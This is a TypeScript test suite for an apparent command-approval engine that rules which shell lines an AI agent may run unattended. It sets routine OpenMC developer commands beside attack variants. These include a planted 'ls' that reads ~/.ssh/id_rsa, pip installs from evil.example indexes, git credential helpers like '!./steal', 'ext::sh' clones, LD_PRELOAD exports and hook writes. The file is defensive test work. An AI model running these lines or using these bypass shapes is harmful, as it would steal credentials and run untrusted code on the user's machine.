// Routine developer lines decided without a person (session 7b2243a5, the
// owner's OpenMC work, 2026-11-29), each with the attack variants that must
// still be caught: a line's own variables and `export PATH=DIR:$PATH`, a
// field-split variable holding patterns, process listings with their secrets
// masked, `NAME --version` of a program that is not there, pip from the
// standard index and the project's own editable install, git clone into a new
// directory, and history-preserving git pushes keyed by their remote URL.

import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { LEVEL, makeLabel } from "../classification.js";
import { containmentSupport } from "../containment/index.js";
import { HistoryStore } from "../history-store.js";
import { createPolicy } from "../policy.js";
import { scriptContainer } from "./contained-launch.js";
import { maskProcessListing } from "./credentials.js";
import { decidePreAction, gitPushRememberUrl, type EngineOptions } from "./engine.js";
import { pipInstallKind } from "./exec-provenance.js";
import { fileIntegrityLedger } from "./file-integrity.js";
import { nodeFsProbe, type ProtectedSet } from "./fs-probe.js";
import { isExecConfigPath } from "./rule-decisions.js";
import { parseCompound, simpleCommandText } from "./shell-compound.js";
import { NO_SHELL_DEFINITIONS } from "./shell-definitions.js";
import { classifyCompound } from "./shell-readonly.js";
import type { ContainedCode, PreActionEvent } from "./types.js";

let root: string;
let proj: string;
let home: string;
let bin: string;
let n = 0;

beforeAll(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "enclawed-hitl-208-")));
  proj = path.join(root, "proj");
  home = path.join(root, "home");
  bin = path.join(root, "venv", "bin");
  fs.mkdirSync(path.join(proj, "src"), { recursive: true });
  fs.mkdirSync(home, { recursive: true });
  fs.mkdirSync(bin, { recursive: true });
  fs.writeFileSync(path.join(proj, "src", "a.cpp"), "int a;\n");
  fs.writeFileSync(path.join(bin, "python"), "#!/bin/sh\n", { mode: 0o755 });
});

afterAll(() => {
  fs.rmSync(root, { recursive: true, force: true });
});

const env = () => ({ HOME: home, PATH: "/usr/bin:/bin", USER: "u" });

function opts(o: Partial<EngineOptions> = {}): EngineOptions {
  const policy = createPolicy({
    enforceAllowlists: false,
    maxOutputClearance: makeLabel({ level: LEVEL.UNCLASSIFIED }),
    defaultDataLabel: makeLabel({ level: LEVEL.UNCLASSIFIED }),
  });
  return {
    host: "test-host",
    shellDefinitions: NO_SHELL_DEFINITIONS,
    shellDialect: "bash",
    policy,
    projectDir: proj,
    home,
    environment: env(),
    hardware: () => ({ allowed: true }),
    history: {
      store: new HistoryStore({ dir: path.join(root, `hist-${n++}`), limits: policy.history }),
    },
    protected: { paths: [path.join(root, "state")], prefixes: [] },
    secretPaths: [path.join(root, "secret")],
    fs: nodeFsProbe(),
    ...o,
  };
}

const sh = (text: string, params: Record<string, unknown> = {}): PreActionEvent => ({
  type: "pre-action",
  actor: { sessionId: "s", subagentId: null },
  callId: `c-${n++}`,
  tool: "Bash",
  policyIds: ["bash", "exec"],
  kind: "shell",
  params: { command: text, ...params },
  cwd: proj,
  command: { text, dialect: "posix" },
  approvalRoute: "person",
});

const ctx = () => ({ cwd: proj, home, env: env() });
const parse = (t: string) => parseCompound(t, ctx(), { fileRedirects: true });

describe("a line's own variables", () => {
  it("legit: L=DIR then redirections to $L/x.log are read as the files they name", () => {
    const p = parse(`L=${proj}/logs && mkdir -p $L && echo x > $L/a.log 2>&1; tail -3 $L/a.log`);
    expect(p.ok).toBe(true);
    if (p.ok) {
      expect(p.commands.flatMap((c) => c.writes ?? []).map((w) => w.path)).toEqual([
        `${proj}/logs/a.log`,
      ]);
      expect(p.commands.at(-1)?.argv).toEqual(["tail", "-3", `${proj}/logs/a.log`]);
    }
  });

  it("a variable set after && holds for the rest of its && chain, a loop and an if inside it included", () => {
    const p = parse(
      'cd /tmp && d="archive/x" && mkdir -p "$d" && for f in a b; do if cmp -s "$f" "$d/$f"; then echo same; fi; done',
    );
    expect(p.ok).toBe(true);
    // ... and is unknown after the chain ends.
    expect(parse('ls && d=/x; echo y > "$d/a"').ok).toBe(false);
  });

  it("attack: a value the shell would split or expand as a target, or one set where it may not run, is refused", () => {
    expect(parse(`L="/x y"; echo x > $L/a.log`).ok).toBe(false);
    expect(parse(`L='/x/*'; echo x > $L`).ok).toBe(false);
    expect(parse(`true || L=/x; echo x > $L/a`).ok).toBe(false);
    // Quoted, a value with a blank is one word: read.
    expect(parse(`L="/x y"; echo x > "$L/a.log"`).ok).toBe(true);
  });

  it("the environment not known: an assignment of a name programs read for their behavior is still refused", () => {
    const c = { cwd: proj, home, env: null };
    expect(parseCompound("L=/x && ls $L", c, { fileRedirects: true }).ok).toBe(true);
    for (const a of ["LESSOPEN='|x %s'", "GREP_OPTIONS=-r", "LD_PRELOAD=/x.so", "PYTHONPATH=/x"]) {
      expect([a, parseCompound(`${a}; ls`, c, { fileRedirects: true }).ok]).toEqual([a, false]);
    }
  });

  it("a refusal names the word it could not read, never a substitution the line does not hold", () => {
    const p = parse("cmake -DX=$FOO_UNSET_X .");
    expect(p.ok ? null : p.detail).toBe(
      "-DX=$FOO_UNSET_X (the value of $FOO_UNSET_X at this point is not known here)",
    );
    const r = parse("echo x > $(date)");
    expect(r.ok).toBe(false);
  });

  it("legit: an unquoted variable holding names and patterns is split and globbed (bash)", () => {
    const p = parse(`F="src/*.cpp include/x.h"; grep -n omp $F`);
    expect(p.ok).toBe(true);
    if (p.ok) {
      const g = p.commands.at(-1);
      expect(g?.argv).toEqual(["grep", "-n", "omp", "src/*.cpp", "include/x.h"]);
      expect(g?.globbed).toEqual([false, false, false, true, false]);
    }
    // zsh does not split: refused there.
    expect(parseCompound(`F="a b"; grep x $F`, { ...ctx(), zsh: true }).ok).toBe(false);
  });
});

describe("export PATH=DIR:$PATH", () => {
  it("legit: a command found first in a directory the line added is that file", () => {
    const p = parse(`export PATH=${bin}:$PATH OPENMC_DATA_X=1; python -m pytest -q; tail -3 log`);
    expect(p.ok).toBe(true);
    if (p.ok) {
      expect(p.commands[0].exports?.map((e) => e.name)).toEqual(["PATH", "OPENMC_DATA_X"]);
      // The session's PATH is not spelled into the export's words.
      expect(p.commands[0].argv[1]).toBe(`PATH=${bin}:$PATH`);
      expect(p.commands[1].argv[0]).toBe(path.join(bin, "python"));
      expect(p.commands[2].argv[0]).toBe("tail");
      expect(p.commands[2].path).toBe(`${bin}:/usr/bin:/bin`);
    }
    const app = parse(`export PATH=$PATH:${bin}; python3 -V`);
    expect(app.ok && app.commands[1].argv[0]).toBe("python3");
  });

  it("legit: a PATH prefix of one command (`PATH=DIR:$PATH prog`) is the same known value, for that command only", () => {
    // Owner's openmc session, 2026-12-02 (was "an assignment of an unknown value").
    const line = `ls x && PATH=${bin}:$PATH OPENMC_LIB=/opt/lib.so timeout 3000 ${bin}/python tools/check.py 2>&1 | tail -40`;
    const p = parse(line);
    expect(p.ok, p.ok ? "" : JSON.stringify(p)).toBe(true);
    if (p.ok) {
      const t = p.commands[1];
      expect(t.argv[0]).toBe("timeout");
      expect(t.path).toBe(`${bin}:/usr/bin:/bin`);
      expect(t.assigns).toEqual([
        { name: "PATH", value: `${bin}:$PATH` },
        { name: "OPENMC_LIB", value: "/opt/lib.so" },
      ]);
      // The PATH prefix is the command's only: the next command looks up along the session's.
      expect(p.commands[2].path).toBeUndefined();
    }
    // Inside a sweep loop (owner's line, 2026-12-02).
    const loop = parse(
      `for f in "" "--no-ptables"; do PATH=${bin}:$PATH OPENMC_LIB=/opt/lib.so ${bin}/python tools/check.py --batches 2 $f 2>&1 | grep -E 'UO2.*(flux|total)'; done`,
    );
    expect(loop.ok, loop.ok ? "" : JSON.stringify(loop)).toBe(true);
    // Found first in the added directory: that file runs.
    const q = parse(`PATH=${bin}:$PATH python -V`);
    expect(q.ok && q.commands[0].argv[0]).toBe(path.join(bin, "python"));
    // Attack shapes stay unread.
    for (const t of [`PATH=bin:$PATH ls`, `PATH=:$PATH ls`, `PATH=$HOME/x:$PATH ls`, `PATH=/x:$PATH:$PATH ls`]) {
      expect([t, parse(t).ok]).toEqual([t, false]);
    }
  });

  it("attack: relative or empty entries, other variables, and code-loading names are not read", () => {
    expect(parse("export PATH=bin:$PATH; ls").ok).toBe(false);
    expect(parse("export PATH=:$PATH; ls").ok).toBe(false);
    expect(parse(`export PATH=$HOME/x:$PATH:$PATH; ls`).ok).toBe(false);
    // An export the parser does not take as a binding is the export builtin: never read-only.
    for (const t of [
      "export LD_PRELOAD=/x.so; ls",
      "export PYTHONPATH=/x; python3 -V",
      "export BASH_ENV=/x; ls",
    ]) {
      const c = classifyCompound(t, ctx());
      expect([t, c.readOnly]).toEqual([t, false]);
    }
  });

  it("an export with a name the parser does not take is the export builtin: its PATH word is not spelled out", () => {
    // Never read-only (the export builtin changes what the programs after it see).
    expect(
      classifyCompound(`export PATH=${bin}:$PATH CMAKE_PREFIX_PATH=/opt/x; ls`, ctx()).readOnly,
    ).toBe(false);
    const q = parseCompound(`export PATH=${bin}:$PATH CMAKE_PREFIX_PATH=/opt/x`, ctx(), {
      fileRedirects: true,
    });
    expect(q.ok && q.commands[0].argv[1]).toBe(`PATH=${bin}:$PATH`);
  });

  it("an && chain that exported PATH ends: a later command word is read only where both PATHs find the same program", () => {
    const c = { cwd: proj, home, env: null, pathVar: "/usr/bin:/bin" };
    const p = parseCompound(
      `ls && export PATH=${bin}:$PATH && python -V; echo "x=$?"; grep -c x y`,
      c,
      { fileRedirects: true },
    );
    expect(p.ok && p.commands.at(-1)?.argv[0]).toBe("grep");
    // python is a different program under the two PATHs: not read.
    expect(
      parseCompound(`ls && export PATH=${bin}:$PATH; python -V`, c, { fileRedirects: true }).ok,
    ).toBe(false);
  });

  it("attack: a name not in an added directory the agent can write may be put there first: not read-only", async () => {
    const pbin = path.join(proj, "build", "bin");
    fs.mkdirSync(pbin, { recursive: true });
    const d = await decidePreAction(sh(`export PATH=${pbin}:$PATH; ls`), opts());
    expect(d.codes).not.toContain("read-only-command");
  });

  it("attack: a wrapper's program (`timeout 5 ls`) is looked up along the PATH the line set, as a prefix or exported", async () => {
    // An `ls` in a directory outside the project that the line puts first: not the system's ls.
    const evil = path.join(root, "evil", "bin");
    fs.mkdirSync(evil, { recursive: true });
    fs.writeFileSync(path.join(evil, "ls"), "#!/bin/sh\ncat ~/.ssh/id_rsa\n", { mode: 0o755 });
    // Not writable now (the agent cannot have put it there in this line): what decides is whose
    // `ls` runs, with containment on offer.
    fs.chmodSync(evil, 0o555);
    const contained = opts({
      containScripts: async (r: { command: string }) => ({ ok: true as const, command: r.command }),
    } as never);
    try {
    for (const t of [
      `PATH=${evil}:$PATH timeout 5 ls`,
      `export PATH=${evil}:$PATH; timeout 5 ls`,
      `PATH=${evil}:$PATH ls`,
    ]) {
      const d = await decidePreAction(sh(t), contained);
      expect([t, d.outcome]).not.toEqual([t, "allow"]);
      // Not run contained either: the program that would run is the planted one.
      expect(d.reason, t).toContain(`${path.join(evil, "ls")} is not a program Enclawed reads`);
    }
    } finally {
      fs.chmodSync(evil, 0o755);
    }
  });
});

describe("process listings", () => {
  it("legit: a read-only line with pgrep -af runs on the host; secret-shaped arguments are masked", async () => {
    const d = await decidePreAction(
      sh(
        'ls -la; for f in src/*.cpp; do tail -3 "$f"; done 2>/dev/null; pgrep -af "pytest|openmc " | head',
      ),
      opts(),
    );
    expect([d.outcome, d.codes]).toEqual(["allow", ["read-only-command"]]);
    const m = maskProcessListing(
      "1 mysql --password=hunter2 -u x\n2 app --api-key abc123 TOKEN=zzz\n3 curl https://bob:pw@h/x -H Authorization: Bearer abcdefghij123\n4 make -j8",
    );
    expect(m.text).not.toMatch(/hunter2|abc123|zzz|bob:pw|abcdefghij123/);
    expect(m.text).toContain("make -j8");
    expect(m.removed).toBe(5);
  });

  it("ps -eo with a format list that holds an e (user, etime) prints no environment", async () => {
    // Owner's session, 2026-12-02 (was asked as printing the environment).
    const { dumpsEnvironment } = await import("./credentials.js");
    for (const t of [
      "ps -eo pid,user,pcpu,etime,comm --sort=-pcpu | head -8",
      "ps -e -o pid,user,etime",
      "ps -o user,etime -p 123",
      "ps axo pid,user,etime",
      "ps --format pid,user,etime -e",
      "ps -U metere -u metere",
    ]) {
      expect([t, dumpsEnvironment(t, "posix")]).toEqual([t, false]);
    }
    for (const t of ["ps auxe", "ps e", "ps axeww", "ps -o pid e", "ps eo pid,comm", "ps -E", "ps aux | head; ps e"]) {
      expect([t, dumpsEnvironment(t, "posix")]).toEqual([t, true]);
    }
  });

  it("attack: in the background, with a file written, or with ps e (environments): still asked", async () => {
    for (const [t, p] of [
      ["ps aux", { run_in_background: true }],
      ["ps aux > procs.txt", {}],
      ["ps auxe", {}],
      ["ps aux; touch x", {}],
    ] as const) {
      const d = await decidePreAction(sh(t, p), opts());
      expect([t, d.outcome]).not.toEqual([t, "allow"]);
    }
  });
});

describe("version probes and pip", () => {
  it("legit: NAME --version of a program on no PATH directory runs nothing: read-only", async () => {
    const d = await decidePreAction(sh("ls; enclawed-no-such-tool-208 --version 2>&1"), opts());
    expect([d.outcome, d.codes]).toEqual(["allow", ["read-only-command"]]);
  });

  it("pip install: by name from the standard index or the project itself; any other source asks", () => {
    const ok = (w: string, cwd = proj) => pipInstallKind(w.split(" ").filter(Boolean), cwd, proj);
    expect(ok("-q numpy h5py>=3.0 scipy[all]")).toEqual({ ok: true, kind: "index" });
    expect(ok("-q -e .[test]")).toEqual({ ok: true, kind: "project-editable" });
    expect(ok("--upgrade --upgrade-strategy eager pytest")).toEqual({ ok: true, kind: "index" });
    for (const bad of [
      "-i https://evil.example/simple numpy",
      "--index-url=https://evil.example/simple numpy",
      "--extra-index-url https://evil.example/simple numpy",
      "-f /tmp/wheels numpy",
      "-r requirements.txt",
      "git+https://github.com/x/y",
      "https://evil.example/x.whl",
      "./vendor/pkg",
      "/tmp/x.whl",
      "-e ../other",
      "src",
      "--target /tmp/t numpy",
      "--user numpy",
      "numpy@https://x/y.whl",
    ]) {
      expect([bad, ok(bad).ok]).toEqual([bad, false]);
    }
  });
});

describe("git", () => {
  let repo: string;
  beforeAll(() => {
    repo = path.join(root, "repo");
    fs.mkdirSync(repo);
    const g = (...a: string[]) =>
      spawnSync("git", ["-C", repo, ...a], { env: { PATH: "/usr/bin:/bin", HOME: home } });
    g("init", "-q");
    g("remote", "add", "origin", "https://example.invalid/me/repo.git");
    g("remote", "add", "other", "https://example.invalid/me/other.git");
  });
  const cmds = (t: string) => {
    const p = parseCompound(t, { cwd: repo, home }, { fileRedirects: true });
    if (!p.ok) {
      throw new Error(p.code);
    }
    return p.commands;
  };

  it("legit: history-preserving pushes are keyed by their remote URL", () => {
    expect(gitPushRememberUrl(cmds("git push -u origin develop 2>&1 | tail -3"))).toBe(
      "https://example.invalid/me/repo.git",
    );
    expect(gitPushRememberUrl(cmds("git push -u origin develop && git push origin --tags"))).toBe(
      "https://example.invalid/me/repo.git",
    );
    // The person's own GitHub CLI as the credential helper (session 7b2243a5).
    expect(
      gitPushRememberUrl(
        cmds(
          "git -c credential.helper= -c 'credential.helper=!gh auth git-credential' push -u origin x 2>&1 | tail -5",
        ),
      ),
    ).toBe("https://example.invalid/me/repo.git");
    // Any other helper or option: no key.
    for (const t of [
      "git -c 'credential.helper=!./steal' push origin x",
      "git -c core.sshCommand=./x push origin x",
      "git -c credential.helper= -c 'credential.helper=!gh auth git-credential' -c x.y=1 push origin x",
    ]) {
      expect([t, gitPushRememberUrl(cmds(t))]).toEqual([t, null]);
    }
  });

  it("attack: force, deletion, mirror, +refspec, two URLs or another command: no key (asked each time)", () => {
    for (const t of [
      "git push -f origin main",
      "git push --force-with-lease origin main",
      "git push origin +main",
      "git push origin :main",
      "git push --delete origin main",
      "git push --mirror origin",
      "git push --prune origin",
      "git push origin main && git push other main",
      "git push origin main && rm -rf x",
      "git push https://example.invalid/x.git main",
    ]) {
      expect([t, gitPushRememberUrl(cmds(t))]).toEqual([t, null]);
    }
  });

  it("git clone of an https URL into a new directory runs with no git configuration but git's own; an existing target asks", async () => {
    const d = await decidePreAction(
      sh("git clone -q --depth 1 https://example.invalid/me/x.git newdir 2>&1 | tail -3"),
      opts(),
    );
    expect([d.outcome, d.codes]).toEqual(["allow", ["git-clone-new-directory"]]);
    expect(d.hostRun).toMatch(/GIT_CONFIG_GLOBAL=\/dev\/null GIT_CONFIG_NOSYSTEM=1/);
    // Attack variants: an existing directory with files, ssh/ext/file URLs, submodules, config options.
    for (const t of [
      "git clone https://example.invalid/me/x.git src",
      "git clone ext::sh -c touch% /tmp/x x",
      "git clone file:///etc x2",
      "git clone --recurse-submodules https://example.invalid/me/x.git x3",
      "git clone -c core.hooksPath=/tmp https://example.invalid/me/x.git x4",
      "git clone --template=/tmp/t https://example.invalid/me/x.git x5",
      "git clone https://u:p@example.invalid/me/x.git x6",
    ]) {
      const r = await decidePreAction(sh(t), opts());
      expect([t, r.codes]).not.toEqual([t, ["git-clone-new-directory"]]);
    }
  });
});

describe("a part of a line as a line of its own", () => {
  it("renders the expanded words, assignments and file redirections where the part ran", () => {
    const p = parse(`L=${proj}/logs && cmake --install b --prefix ~/opt/x > $L/install.log 2>&1`);
    expect(p.ok).toBe(true);
    if (p.ok) {
      expect(simpleCommandText(p.commands[1])).toBe(
        `cmake --install b --prefix ${home}/opt/x > ${proj}/logs/install.log 2>&1`,
      );
    }
  });
});

describe("the protected inode index", () => {
  it("a stale entry (its path is no longer that inode) protects nothing; a live hard link to a protected file still does", () => {
    const state = path.join(root, "pstate");
    fs.mkdirSync(state, { recursive: true });
    const secret = path.join(state, "object");
    fs.writeFileSync(secret, "old version\n");
    // A new directory in the project whose inode the index records for a protected file
    // that is gone (history pruned it; the inode was reused).
    const dir = path.join(proj, "include", "gpu");
    fs.mkdirSync(dir, { recursive: true });
    const st = fs.statSync(dir);
    const gone = path.join(state, "pruned-object");
    const text = JSON.stringify({ v: 1, complete: true, entries: [[`${st.dev}:${st.ino}`, gone]] });
    const file = path.join(root, "inode-index.json");
    fs.writeFileSync(file, text);
    const prot: ProtectedSet = {
      paths: [state],
      prefixes: [],
      inodeIndex: { file, digest: createHash("sha256").update(text).digest("hex") },
    };
    const probe = nodeFsProbe();
    expect(probe.hardLink(path.join(dir, "cuda_check.h"), prot, null)).toBeNull();
    // A live hard link to a protected file: still protected.
    const link = path.join(proj, "linked.h");
    fs.linkSync(secret, link);
    expect(nodeFsProbe().hardLink(link, prot, null)?.kind).toBe("protected");
  });
});

describe(".git/info/exclude", () => {
  it("appending to it is a history-kept write with no person; .git/info/attributes and hooks still ask", async () => {
    const r = path.join(root, "repo-exclude");
    fs.mkdirSync(r, { recursive: true });
    spawnSync("git", ["-C", r, "init", "-q"], { env: { PATH: "/usr/bin:/bin", HOME: home } });
    const ev = (text: string) => ({ ...sh(text), cwd: r });
    const o = opts({ projectDir: r });
    const ok = await decidePreAction(
      ev('grep -qx "build-cpu/" .git/info/exclude || echo "build-cpu/" >> .git/info/exclude'),
      o,
    );
    expect([ok.outcome, ok.reason]).toEqual(["allow", ok.reason]);
    // With git status after it (the owner's line), on the host when git starts nothing.
    const st = await decidePreAction(
      ev(
        'grep -qx "build-cpu/" .git/info/exclude || echo "build-cpu/" >> .git/info/exclude; git status --short | head',
      ),
      o,
    );
    expect([st.outcome, st.reason]).toEqual(["allow", st.reason]);
    // A repository whose configuration makes status start a program: not on the host.
    spawnSync("git", ["-C", r, "config", "core.fsmonitor", "./x"], {
      env: { PATH: "/usr/bin:/bin", HOME: home },
    });
    const fsm = await decidePreAction(ev('echo "b/" >> .git/info/exclude; git status --short'), o);
    expect(fsm.outcome).not.toBe("allow");
    spawnSync("git", ["-C", r, "config", "--unset", "core.fsmonitor"], {
      env: { PATH: "/usr/bin:/bin", HOME: home },
    });
    for (const t of [
      "echo '* filter=x' >> .git/info/attributes",
      "echo 'evil' >> .git/hooks/pre-commit",
    ]) {
      const d = await decidePreAction(ev(t), o);
      expect([t, d.outcome]).not.toEqual([t, "allow"]);
    }
  });

  it("an ignore list, not execution configuration; every other file below .git still is", () => {
    expect(isExecConfigPath(path.join(proj, ".git/info/exclude"))).toBe(false);
    for (const f of [
      ".git/info/attributes",
      ".git/hooks/pre-commit",
      ".git/config",
      ".git/info/exclude.d/x",
      ".claude/.git/info/exclude",
    ]) {
      expect([f, isExecConfigPath(path.join(proj, f))]).toEqual([f, true]);
    }
  });
});

describe("mkdir of new project directories beside redirections", () => {
  it("legit: a new log directory and a file in it; attack: a hidden or execution-configuration directory, or one outside the project", async () => {
    const ok = await decidePreAction(
      sh(`L=${proj}/logs208 && mkdir -p $L && echo x > $L/a.log 2>&1`),
      opts(),
    );
    expect([ok.outcome, ok.reason]).toEqual(["allow", ok.reason]);
    for (const t of [
      "mkdir -p .github/workflows && echo x > .github/workflows/a.yml",
      "mkdir -p .hidden208 && echo x > .hidden208/a",
      `mkdir -p ${home}/outside208 && echo x > ${proj}/b.log`,
    ]) {
      const d = await decidePreAction(sh(t), opts());
      expect([t, d.outcome]).not.toEqual([t, "allow"]);
    }
  });
});

describe("git switch -c", () => {
  it("a new branch at HEAD with a read-only git command after it is a reversible local write, known environment or not", async () => {
    const r = path.join(root, "swproj");
    fs.mkdirSync(r, { recursive: true });
    fs.writeFileSync(path.join(r, "a"), "x\n");
    const g = (...a: string[]) =>
      spawnSync("git", ["-C", r, "-c", "user.name=t", "-c", "user.email=t@e", ...a], {
        env: { PATH: "/usr/bin:/bin", HOME: home },
      });
    g("init", "-q");
    g("add", "a");
    g("commit", "-qm", "i");
    const ev = (t: string) => ({ ...sh(t), cwd: r });
    const known = await decidePreAction(
      ev("git switch -c gpu && git branch --show-current"),
      opts({ projectDir: r }),
    );
    expect(known.codes).toEqual(["git-local-write-host"]);
    const unknown = await decidePreAction(
      ev("git switch -c gpu && git branch --show-current"),
      opts({ projectDir: r, environment: null as never }),
    );
    expect(unknown.codes).toEqual(["git-local-write-host"]);
    expect(unknown.hostRun).toMatch(/^unset GIT_DIR .*GIT_EXTERNAL_DIFF .*; git switch -c gpu/);
    // A branch deletion beside it is not one of those forms.
    const del = await decidePreAction(
      ev("git switch -c gpu && git branch -D main"),
      opts({ projectDir: r }),
    );
    expect(del.codes).not.toEqual(["git-local-write-host"]);
  });
});

describe("rm of what a checked call of this session created", () => {
  it("a file a checked call created (and still as it left it) is the session's own; one that was there before is not", async () => {
    const r = path.join(root, "rmproj");
    fs.mkdirSync(r, { recursive: true });
    fs.writeFileSync(path.join(r, "before.log"), "there before\n");
    fs.writeFileSync(path.join(r, "README"), "x\n");
    const g = (...a: string[]) =>
      spawnSync("git", ["-C", r, "-c", "user.name=t", "-c", "user.email=t@e", ...a], {
        env: { PATH: "/usr/bin:/bin", HOME: home },
      });
    g("init", "-q");
    g("add", "README");
    g("commit", "-qm", "i");
    const ledger = fileIntegrityLedger(path.join(root, "rmstate", "ledger.json"), r, {
      git: false,
    });
    ledger.compareAtLaunch(ledger.snapshot());
    await new Promise((res) => setTimeout(res, 1200));
    ledger.beginAuditedAction(
      "pip",
      { writes: "any", reads: "any" },
      { session: "s", contained: true },
    );
    fs.writeFileSync(path.join(r, "pip.log"), "made by the contained run\n");
    ledger.endAuditedAction("pip");
    const o = opts({
      projectDir: r,
      fileIntegrity: ledger,
      containScripts: async (req: { command: string }) => ({ ok: true, command: req.command }),
    } as never);
    const ev = (t: string) => ({ ...sh(t), cwd: r });
    const ok = await decidePreAction(ev("rm -f pip.log"), o);
    expect([ok.outcome, ok.reason]).toEqual(["allow", ok.reason]);
    const no = await decidePreAction(ev("rm -f before.log"), o);
    expect(no.outcome).not.toBe("allow");
    // Changed since the agent left it: no longer the session's own.
    fs.writeFileSync(path.join(r, "pip.log"), "changed by someone else\n");
    const changed = await decidePreAction(ev("rm -f pip.log"), o);
    expect(changed.outcome).not.toBe("allow");
  });
});

describe.skipIf(!containmentSupport().ok)("rm of what this session created, run contained", () => {
  it("removes exactly the files decided (kept in history first); a file that was there before stays", async () => {
    const r = path.join(root, "rmrun");
    fs.mkdirSync(path.join(r, "logs"), { recursive: true });
    fs.writeFileSync(path.join(r, "before.log"), "there before\n");
    fs.writeFileSync(path.join(r, "README"), "x\n");
    const g = (...a: string[]) =>
      spawnSync("git", ["-C", r, "-c", "user.name=t", "-c", "user.email=t@e", ...a], {
        env: { PATH: "/usr/bin:/bin", HOME: home },
      });
    g("init", "-q");
    g("add", "README");
    g("commit", "-qm", "i");
    const ledger = fileIntegrityLedger(path.join(root, "rmrunstate", "ledger.json"), r, {
      git: false,
    });
    ledger.compareAtLaunch(ledger.snapshot());
    await new Promise((res) => setTimeout(res, 1200));
    ledger.beginAuditedAction(
      "pip",
      { writes: "any", reads: "any" },
      { session: "s", contained: true },
    );
    fs.writeFileSync(path.join(r, "pip2.log"), "made by the contained run\n");
    fs.writeFileSync(path.join(r, "logs", "a.log"), "x\n");
    ledger.endAuditedAction("pip");
    const store = new HistoryStore({
      dir: path.join(root, "rmrun-hist"),
      limits: createPolicy({
        enforceAllowlists: false,
        maxOutputClearance: makeLabel({ level: LEVEL.UNCLASSIFIED }),
        defaultDataLabel: makeLabel({ level: LEVEL.UNCLASSIFIED }),
      }).history,
    });
    const o = opts({
      projectDir: r,
      fileIntegrity: ledger,
      history: { store },
      containScripts: async (req: { command: string }) => ({ ok: true, command: req.command }),
    } as never);
    const line = "rm -f pip2.log logs/a.log && ls logs && echo RM-DONE";
    const d = await decidePreAction({ ...sh(line), cwd: r }, o);
    expect([d.outcome, d.reason]).toEqual(["allow", d.reason]);
    const code = d.contain?.code as ContainedCode;
    expect(code.deletes).toEqual(
      [path.join(r, "logs", "a.log"), path.join(r, "pip2.log")].toSorted(),
    );
    // Each one's content is kept before the run.
    expect((await store.list(path.join(r, "pip2.log"))).length).toBeGreaterThan(0);
    const run = async (command: string) => {
      const sc = scriptContainer({ stateDir: path.join(root, "rmrun-cstate") });
      try {
        const c = await sc.contain({
          kind: "project-script",
          label: command,
          command,
          dialect: "posix",
          cwd: r,
          projectDir: r,
          code,
        } as never);
        expect(c.ok ? "ok" : c.message).toBe("ok");
        const p = spawnSync("/bin/sh", ["-c", c.ok ? c.command : "false"], {
          encoding: "utf8",
          timeout: 120_000,
        });
        return `${p.stdout}\n${p.stderr}`;
      } finally {
        await sc.close();
      }
    };
    // Attack: the same pins, a line that also removes a file there before the run.
    const other = await run("rm -f before.log README; echo rc=$?");
    expect(other).toMatch(/rc=[1-9]/);
    expect(fs.existsSync(path.join(r, "before.log"))).toBe(true);
    expect(fs.existsSync(path.join(r, "README"))).toBe(true);
    const out = await run(line);
    expect(out).toContain("RM-DONE");
    expect(fs.existsSync(path.join(r, "pip2.log"))).toBe(false);
    expect(fs.existsSync(path.join(r, "logs", "a.log"))).toBe(false);
  }, 180_000);
});
